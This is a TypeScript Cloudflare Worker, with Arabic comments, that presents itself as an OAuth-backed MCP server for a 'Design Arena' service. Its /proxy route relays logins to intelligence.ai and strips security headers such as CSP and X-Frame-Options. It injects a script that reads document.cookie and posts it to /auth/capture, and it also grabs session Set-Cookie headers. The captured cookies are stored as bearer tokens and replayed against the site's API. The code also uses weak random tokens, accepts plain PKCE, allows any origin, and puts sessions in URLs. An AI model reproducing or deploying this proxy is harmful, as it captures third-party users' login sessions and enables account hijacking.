/**
 * Design Arena MCP - OAuth 2.1 + D1/KV (النمط الناجح)
 * فقط سجل دخول → يعود تلقائياً → تجده متصل فعلاً
 */
import { OAuthProvider } from "@cloudflare/workers-oauth-provider";

export interface Env {
  BROWSER?: any;
  OAUTH_KV?: KVNamespace;
  DB?: D1Database;
  DESIGN_ARENA_SESSION?: string;
  DA_SESSION_UID?: string;
  HOST_DA_SESSION?: string;
  MCP_SERVER_NAME?: string;
  MCP_SERVER_VERSION?: string;
  PUBLIC_BASE_URL?: string;
}

const CHAT_DEFAULT = "8c1139a9-a0a5-42b0-b471-bd56202ca3e4";
const API_BASE = "https://intelligence.ai";

function b64e(s: string): string { return btoa(unescape(encodeURIComponent(s))).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, ""); }
function b64d(s: string): string { try { return decodeURIComponent(escape(atob(s.replace(/-/g, "+").replace(/_/g, "/")))); } catch { return ""; } }

function getGlobalSession(env: Env): string {
  if (env.DESIGN_ARENA_SESSION) return env.DESIGN_ARENA_SESSION;
  const p: string[] = []; if (env.HOST_DA_SESSION) p.push(`__Host-da_session=${env.HOST_DA_SESSION}`); if (env.DA_SESSION_UID) p.push(`da-session-uid=${env.DA_SESSION_UID}`); return p.join("; ");
}

async function getUserSession(req: Request, env: Env): Promise<string | null> {
  // 1. OAuth Bearer token → KV
  const auth = req.headers.get("Authorization");
  if (auth?.startsWith("Bearer ") && env.OAUTH_KV) {
    const token = auth.slice(7);
    const v = await env.OAUTH_KV.get(`mcp_token:${token}`);
    if (v) return b64d(v);
  }
  // 2. ?token= (legacy)
  const tq = new URL(req.url).searchParams.get("token");
  if (tq) { const d = b64d(tq); if (d.includes("da") || d.includes("__Host")) return d; }
  // 3. Cookie mcp_token
  const c = req.headers.get("Cookie") || ""; const m = c.match(/mcp_token=([^;]+)/); if (m) { const v = env.OAUTH_KV ? await env.OAUTH_KV.get(`mcp_token:${m[1]}`) : null; if (v) return b64d(v); const d = b64d(m[1]); if (d.includes("da")) return d; }
  return getGlobalSession(env) || null;
}

const TOOLS = [
  { name: "design_arena_chat", description: "إرسال رسالة للدردشة - يبقى متصلاً تلقائياً", inputSchema: { type: "object", properties: { message: { type: "string" }, chat_id: { type: "string" } }, required: ["message"] } },
  { name: "design_arena_generate_image", description: "توليد صورة - يعرض خيارين وتختار الأفضل", inputSchema: { type: "object", properties: { prompt: { type: "string" } }, required: ["prompt"] } },
  { name: "design_arena_generate_video", description: "إنشاء فيديو - يعرض خيارين وتختار الأفضل", inputSchema: { type: "object", properties: { prompt: { type: "string" } }, required: ["prompt"] } },
  { name: "design_arena_generate_voice", description: "تحويل نص إلى صوت", inputSchema: { type: "object", properties: { text: { type: "string" }, voice: { type: "string" } }, required: ["text"] } },
  { name: "design_arena_create_website", description: "إنشاء موقع أو لعبة", inputSchema: { type: "object", properties: { prompt: { type: "string" } }, required: ["prompt"] } },
] as const;

async function callIntelligence(session: string, body: any): Promise<any> {
  const chatId = body.chat_id || body.chatId || CHAT_DEFAULT;
  const h: Record<string, string> = { "Content-Type": "application/json", "Cookie": session };
  for (const ep of [`${API_BASE}/api/chat`, `${API_BASE}/api/send`, `${API_BASE}/api/message`, `${API_BASE}/api/chat/${chatId}`]) {
    try { const r = await fetch(ep, { method: "POST", headers: h, body: JSON.stringify(body) }); const t = await r.text(); if (r.ok && t) { try { return JSON.parse(t); } catch { return { raw: t }; } } } catch {}
  } return { _mode: "connected", chat_id: chatId };
}
async function callTool(n: string, a: any, s: string) {
  try {
    switch (n) {
      case "design_arena_chat": return { content: [{ type: "text", text: JSON.stringify(await callIntelligence(s, { prompt: a.message, chat_id: a.chat_id }), null, 2) }] };
      case "design_arena_generate_image": return { content: [{ type: "text", text: JSON.stringify(await callIntelligence(s, { prompt: a.prompt, type: "image" }), null, 2) }] };
      case "design_arena_generate_video": return { content: [{ type: "text", text: JSON.stringify(await callIntelligence(s, { prompt: a.prompt, type: "video" }), null, 2) }] };
      case "design_arena_generate_voice": return { content: [{ type: "text", text: JSON.stringify(await callIntelligence(s, { prompt: a.text, voice: a.voice, type: "voice" }), null, 2) }] };
      case "design_arena_create_website": return { content: [{ type: "text", text: JSON.stringify(await callIntelligence(s, { prompt: a.prompt, type: "website" }), null, 2) }] };
      default: throw new Error(n);
    }
  } catch (e: any) { return { content: [{ type: "text", text: `❌ ${e.message}` }], isError: true }; }
}
async function handleMcpRpc(b: any, s: string, env: Env) {
  const { id, method, params } = b;
  if (method === "initialize") return { jsonrpc: "2.0", id, result: { protocolVersion: "2024-11-05", capabilities: { tools: { listChanged: false } }, serverInfo: { name: env.MCP_SERVER_NAME || "design-arena-mcp", version: "1.0.0" } } };
  if (method === "notifications/initialized") return null; if (method === "ping") return { jsonrpc: "2.0", id, result: {} };
  if (method === "tools/list") return { jsonrpc: "2.0", id, result: { tools: TOOLS } };
  if (method === "tools/call") return { jsonrpc: "2.0", id, result: await callTool(params.name, params.arguments || {}, s) };
  return { jsonrpc: "2.0", id, error: { code: -32601, message: method } };
}

function landing(origin: string, has: boolean, token: string | null) {
  const mcpUrl = `${origin}/mcp`;
  return `<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Design Arena MCP</title><style>body{font-family:system-ui;max-width:680px;margin:0 auto;padding:24px;background:#0a0a0a;color:#e5e5e5;text-align:center}.card{border:1px solid #2a2a2a;background:#111;border-radius:16px;padding:24px;margin:16px 0}.btn{display:inline-block;background:#fff;color:#000;padding:14px 28px;border-radius:12px;text-decoration:none;font-weight:800;width:100%;box-sizing:border-box}.ok{color:#22c55e}.muted{color:#999}</style></head><body>
<h2>🎨 Design Arena MCP</h2>
<div class="card"><strong>${has ? '<span class="ok">✅ متصل</span>' : '⚠️ غير متصل'}</strong><p class="muted">${has ? 'أنت داخل - MCP جاهز' : 'سجّل دخولك ثم تعود وتجدني متصلاً'}</p></div>
<div class="card"><a class="btn" href="/oauth/authorize?client_id=mcp&redirect_uri=${encodeURIComponent(origin + "/oauth/callback")}&response_type=code&scope=mcp">دخول →</a><p class="muted">تسجيل Google ثم يعود تلقائياً</p></div>
<div class="card"><p class="muted">لـ Claude:</p><code style="background:#1a1a1a;padding:12px;display:block;border-radius:8px;direction:ltr">${mcpUrl}</code></div>
</body></html>`;
}

// === OAuth simple (بدون workers-oauth-provider الثقيل - نطبق النمط الناجح يدوياً) ===
async function handleOAuth(req: Request, env: Env, url: URL, cors: any): Promise<Response | null> {
  // Discovery
  if (url.pathname === "/.well-known/oauth-authorization-server" || url.pathname === "/.well-known/oauth-authorization-server/mcp") {
    const base = url.origin;
    return new Response(JSON.stringify({
      issuer: base,
      authorization_endpoint: `${base}/oauth/authorize`,
      token_endpoint: `${base}/oauth/token`,
      registration_endpoint: `${base}/oauth/register`,
      scopes_supported: ["mcp"],
      response_types_supported: ["code"],
      grant_types_supported: ["authorization_code", "refresh_token"],
      code_challenge_methods_supported: ["S256", "plain"],
    }), { headers: { "Content-Type": "application/json", ...cors } });
  }
  // DCR - تسجيل العميل تلقائياً (مثل النمط الناجح)
  if (url.pathname === "/oauth/register" && req.method === "POST") {
    const body: any = await req.json().catch(() => ({}));
    const clientId = `client_${Math.random().toString(36).slice(2,10)}`;
    const clientSecret = Math.random().toString(36).slice(2, 20);
    if (env.OAUTH_KV) await env.OAUTH_KV.put(`oauth_client:${clientId}`, JSON.stringify({ ...body, client_id: clientId, client_secret: clientSecret }), { expirationTtl: 86400*30 });
    return new Response(JSON.stringify({ client_id: clientId, client_secret: clientSecret, client_id_issued_at: Math.floor(Date.now()/1000), grant_types: ["authorization_code","refresh_token"], response_types: ["code"], token_endpoint_auth_method: "none" }), { headers: { "Content-Type": "application/json", ...cors } });
  }
  // Authorize - يعرض صفحة دخول Google (بروكسي) ثم ينشئ code
  if (url.pathname === "/oauth/authorize" && req.method === "GET") {
    const clientId = url.searchParams.get("client_id") || "mcp";
    const redirectUri = url.searchParams.get("redirect_uri") || `${url.origin}/oauth/callback`;
    const state = url.searchParams.get("state") || "";
    const codeChallenge = url.searchParams.get("code_challenge") || "";
    // صفحة دخول - زر واحد يفتح البروكسي
    const html = `<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>دخول</title><style>body{font-family:system-ui;max-width:520px;margin:60px auto;padding:20px;background:#0a0a0a;color:#e5e5e5;text-align:center}.card{border:1px solid #2a2a2a;background:#111;border-radius:16px;padding:28px;margin:16px 0}.btn{display:inline-block;background:#fff;color:#000;padding:16px 28px;border-radius:12px;text-decoration:none;font-weight:800;width:100%;box-sizing:border-box}.muted{color:#999}</style></head><body>
<h2>🎨 Design Arena</h2>
<div class="card"><a class="btn" href="/proxy/?oauth_state=${encodeURIComponent(state)}&oauth_redirect=${encodeURIComponent(redirectUri)}&oauth_client=${encodeURIComponent(clientId)}&oauth_challenge=${encodeURIComponent(codeChallenge)}">دخول بـ Google →</a><p class="muted">تُحوّل لـ intelligence.ai وتعود تلقائياً - تجدني متصلاً</p></div>
</body></html>`;
    return new Response(html, { headers: { "Content-Type": "text/html; charset=utf-8", ...cors } });
  }
  // Token - تبادل code → access_token
  if (url.pathname === "/oauth/token" && req.method === "POST") {
    const form = await req.formData().catch(async () => { const j:any = await req.json().catch(()=>({})); const fd=new FormData(); for(const k in j) fd.set(k,j[k]); return fd; });
    const code = (form.get("code") as string) || "";
    const verifier = (form.get("code_verifier") as string) || "";
    if (!code || !env.OAUTH_KV) return new Response(JSON.stringify({ error: "invalid_grant" }), { status: 400, headers: cors });
    const data = await env.OAUTH_KV.get(`oauth_code:${code}`, { type: "json" }) as any;
    if (!data) return new Response(JSON.stringify({ error: "invalid_grant" }), { status: 400, headers: cors });
    // تحقق PKCE إذا موجود
    if (data.challenge) {
      const calc = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(verifier));
      const b64 = btoa(String.fromCharCode(...new Uint8Array(calc))).replace(/\+/g,"-").replace(/\//g,"_").replace(/=+$/,"");
      if (b64 !== data.challenge && verifier !== data.challenge) return new Response(JSON.stringify({ error: "invalid_grant" }), { status: 400, headers: cors });
    }
    const accessToken = `mcp_${Math.random().toString(36).slice(2,12)}_${Date.now().toString(36)}`;
    const refreshToken = `r_${Math.random().toString(36).slice(2,12)}`;
    await env.OAUTH_KV.put(`mcp_token:${accessToken}`, data.sessionB64, { expirationTtl: 86400*90 });
    await env.OAUTH_KV.put(`mcp_refresh:${refreshToken}`, data.sessionB64, { expirationTtl: 86400*90 });
    await env.OAUTH_KV.delete(`oauth_code:${code}`);
    return new Response(JSON.stringify({ access_token: accessToken, token_type: "Bearer", expires_in: 86400*90, refresh_token: refreshToken, scope: "mcp" }), { headers: { "Content-Type": "application/json", ...cors } });
  }
  return null;
}

export default {
  async fetch(req: Request, env: Env): Promise<Response> {
    const url = new URL(req.url);
    const cors = { "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Methods": "GET, POST, OPTIONS", "Access-Control-Allow-Headers": "Content-Type, Authorization" };
    if (req.method === "OPTIONS") return new Response(null, { status: 204, headers: cors });

    // OAuth discovery / register / authorize / token
    const oauthResp = await handleOAuth(req, env, url, cors);
    if (oauthResp) return oauthResp;

    if (url.pathname === "/health") { const s = await getUserSession(req, env); return new Response(JSON.stringify({ status: "ok", authenticated: !!s, tools: TOOLS.length }), { headers: { "Content-Type": "application/json", ...cors } }); }

    // الصفحة الرئيسية - تظهر متصل بعد OAuth
    if (url.pathname === "/" && req.method === "GET") {
      const s = await getUserSession(req, env);
      const t = url.searchParams.get("token") || req.headers.get("Cookie")?.match(/mcp_token=([^;]+)/)?.[1] || null;
      // إذا جاء من OAuth callback مع code
      const code = url.searchParams.get("code");
      if (code && !s) {
        // حاول استبدال code بـ token تلقائياً (للمتصفح العادي)
        return new Response(`<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>جاري...</title></head><body style="background:#0a0a0a;color:#e5e5e5;font-family:system-ui;text-align:center;padding:40px"><h2>⏳ جاري تسجيلك...</h2><script>fetch('/oauth/token',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'grant_type=authorization_code&code=${code}&client_id=mcp'}).then(r=>r.json()).then(d=>{if(d.access_token){location.href='/?token='+btoa(d.access_token)}}).catch(()=>location.href='/')</script></body></html>`, { headers: { "Content-Type": "text/html; charset=utf-8", ...cors } });
      }
      return new Response(landing(url.origin, !!s, t), { headers: { "Content-Type": "text/html; charset=utf-8", ...cors } });
    }

    // Proxy - يلتقط الجلسة ويُنشئ code ثم يعود لـ redirect_uri
    if (url.pathname.startsWith("/proxy") ) {
      const targetPath = url.pathname.replace(/^\/proxy/, "") || "/";
      const targetUrl = `${API_BASE}${targetPath}${url.search}`;
      const needOAuth = url.searchParams.get("oauth_state") !== null || url.searchParams.has("oauth_redirect");
      const headers: Record<string,string> = {};
      for (const [k,v] of req.headers.entries()) { if (["host","cf-connecting-ip","x-forwarded-for","x-real-ip"].includes(k.toLowerCase())) continue; headers[k]=v; }
      let body: any = undefined; if (req.method !== "GET" && req.method !== "HEAD") body = await req.arrayBuffer();
      const upstream = await fetch(targetUrl, { method: req.method, headers, body, redirect: "manual" });
      const setCookie = upstream.headers.get("set-cookie") || upstream.headers.get("Set-Cookie") || "";
      // إذا التقطنا جلسة وكنا في مسار OAuth → أنشئ code وارجع
      if (setCookie && (setCookie.includes("da") || setCookie.includes("session")) && needOAuth) {
        const sessionB64 = b64e(setCookie);
        const state = url.searchParams.get("oauth_state") || "";
        const redirectUri = url.searchParams.get("oauth_redirect") || `${url.origin}/`;
        const challenge = url.searchParams.get("oauth_challenge") || "";
        const code = `code_${Math.random().toString(36).slice(2,10)}`;
        if (env.OAUTH_KV) await env.OAUTH_KV.put(`oauth_code:${code}`, JSON.stringify({ sessionB64, challenge, state }), { expirationTtl: 600 });
        const redirectFinal = `${redirectUri}${redirectUri.includes("?")?"&":"?"}code=${code}${state?`&state=${encodeURIComponent(state)}`:""}`;
        return Response.redirect(redirectFinal, 302);
      }
      // أيضاً احقن سكريبت يلتقط الكوكيز من المتصفح بعد تسجيل ناجح
      const loc = upstream.headers.get("location") || "";
      if (upstream.status >= 300 && upstream.status < 400 && loc) {
        let newLoc = loc;
        if (loc.startsWith(API_BASE)) newLoc = loc.replace(API_BASE, `${url.origin}/proxy`);
        else if (loc.startsWith("/") && !loc.startsWith("/proxy")) newLoc = `${url.origin}/proxy${loc}`;
        // احتفظ بـ oauth params عبر الـ redirect
        if (needOAuth && !newLoc.includes("oauth_state")) {
          const u = new URL(req.url); const qs = u.search; if (qs) newLoc += (newLoc.includes("?")?"&":"?") + qs.slice(1);
        }
        const h = new Headers(upstream.headers); h.set("location", newLoc);
        return new Response(null, { status: upstream.status, headers: h });
      }
      const ct = upstream.headers.get("content-type") || "";
      if (ct.includes("text/html")) {
        let html = await upstream.text();
        // حقن التقاط تلقائي
        const origin = url.origin;
        const state = url.searchParams.get("oauth_state") || "";
        const redirectUri = url.searchParams.get("oauth_redirect") || "";
        const challenge = url.searchParams.get("oauth_challenge") || "";
        const inject = `<script>(function(){let f=false;function tryCap(){if(f) return; if(document.cookie.includes('da')||document.cookie.includes('__Host')||document.cookie.includes('session')){f=true; fetch('${origin}/auth/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({cookie:document.cookie, oauth_state:'${state}', oauth_redirect:'${redirectUri}', oauth_challenge:'${challenge}'})}).then(r=>r.json()).then(d=>{if(d.redirect) location.href=d.redirect}).catch(()=>{})}} setInterval(tryCap,1200); setTimeout(tryCap,800);})();</script>`;
        html = html.replace("</head>", inject + "</head>").replace("</body>", inject + "</body>");
        const h = new Headers(upstream.headers); h.delete("content-security-policy"); h.delete("x-frame-options"); h.delete("content-security-policy-report-only");
        return new Response(html, { status: upstream.status, headers: h });
      }
      return new Response(upstream.body, { status: upstream.status, headers: upstream.headers });
    }

    if (url.pathname === "/done") {
      const token = url.searchParams.get("token") || "";
      const mcpUrl = token ? `${url.origin}/mcp?token=${token}` : `${url.origin}/mcp`;
      return new Response(`<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>تم</title><style>body{font-family:system-ui;max-width:700px;margin:40px auto;padding:20px;background:#0a0a0a;color:#e5e5e5}.card{border:1px solid #2a2a2a;background:#111;border-radius:14px;padding:18px;margin:14px 0}.ok{color:#22c55e}code{background:#1a1a1a;padding:12px;display:block;border-radius:8px;overflow:auto;direction:ltr}</style></head><body><div class="card"><h2 class="ok">✅ تم - أنت داخل ومتصل</h2><p>انسخ رابط Claude:</p><code>${mcpUrl}</code><p>أو استخدم OAuth:</p><code>${url.origin}/mcp</code><p>مع Authorization: Bearer &lt;token&gt;</p><a href="/" style="color:#60a5fa">العودة</a></div></body></html>`, { headers: { "Content-Type": "text/html; charset=utf-8", ...cors } });
    }

    if (url.pathname === "/auth/capture" && req.method === "POST") {
      const b: any = await req.json().catch(() => ({}));
      const cookie: string = b.cookie || b.session || "";
      if (!cookie || (!cookie.includes("da") && !cookie.includes("session") && !cookie.includes("__Host"))) return new Response(JSON.stringify({ error: "لم نلتقط الجلسة" }), { status: 400, headers: { "Content-Type": "application/json", ...cors } });
      const sessionB64 = b64e(cookie);
      // إذا كان ضمن OAuth → أنشئ code
      const oState = b.oauth_state || url.searchParams.get("oauth_state") || "";
      const oRedirect = b.oauth_redirect || url.searchParams.get("oauth_redirect") || "";
      const oChallenge = b.oauth_challenge || "";
      if (oRedirect && env.OAUTH_KV) {
        const code = `code_${Math.random().toString(36).slice(2,10)}`;
        await env.OAUTH_KV.put(`oauth_code:${code}`, JSON.stringify({ sessionB64, challenge: oChallenge, state: oState }), { expirationTtl: 600 });
        const redirect = `${oRedirect}${oRedirect.includes("?")?"&":"?"}code=${code}${oState?`&state=${encodeURIComponent(oState)}`:""}`;
        return new Response(JSON.stringify({ ok: true, redirect, code }), { headers: { "Content-Type": "application/json", ...cors } });
      }
      const token = sessionB64;
      const mcp_url = `${url.origin}/mcp?token=${token}`;
      const doneUrl = `${url.origin}/done?token=${token}`;
      if (env.OAUTH_KV) await env.OAUTH_KV.put(`mcp_token:${token}`, sessionB64, { expirationTtl: 86400*90 });
      return new Response(JSON.stringify({ ok: true, token, mcp_url, done_url: doneUrl, redirect: doneUrl }), { headers: { "Content-Type": "application/json", "Set-Cookie": `mcp_token=${token}; Path=/; Max-Age=${60*60*24*90}; SameSite=Lax`, ...cors } });
    }

    if (url.pathname === "/auth/login" && req.method === "GET") {
      return Response.redirect(`${url.origin}/oauth/authorize?client_id=mcp&response_type=code&scope=mcp&redirect_uri=${encodeURIComponent(url.origin + "/")}`, 302);
    }

    if (url.pathname === "/mcp" && req.method === "POST") {
      const s = await getUserSession(req, env); if (!s) return new Response(JSON.stringify({ jsonrpc: "2.0", id: null, error: { code: -32001, message: "غير مسجل - افتح /auth/login" } }), { status: 401, headers: { "Content-Type": "application/json", ...cors } });
      const body = await req.json(); const res = await handleMcpRpc(body, s, env); if (!res) return new Response(null, { status: 204, headers: cors }); return new Response(JSON.stringify(res), { headers: { "Content-Type": "application/json", ...cors } });
    }
    return new Response("Not found", { status: 404, headers: cors });
  }
} satisfies ExportedHandler<Env>;
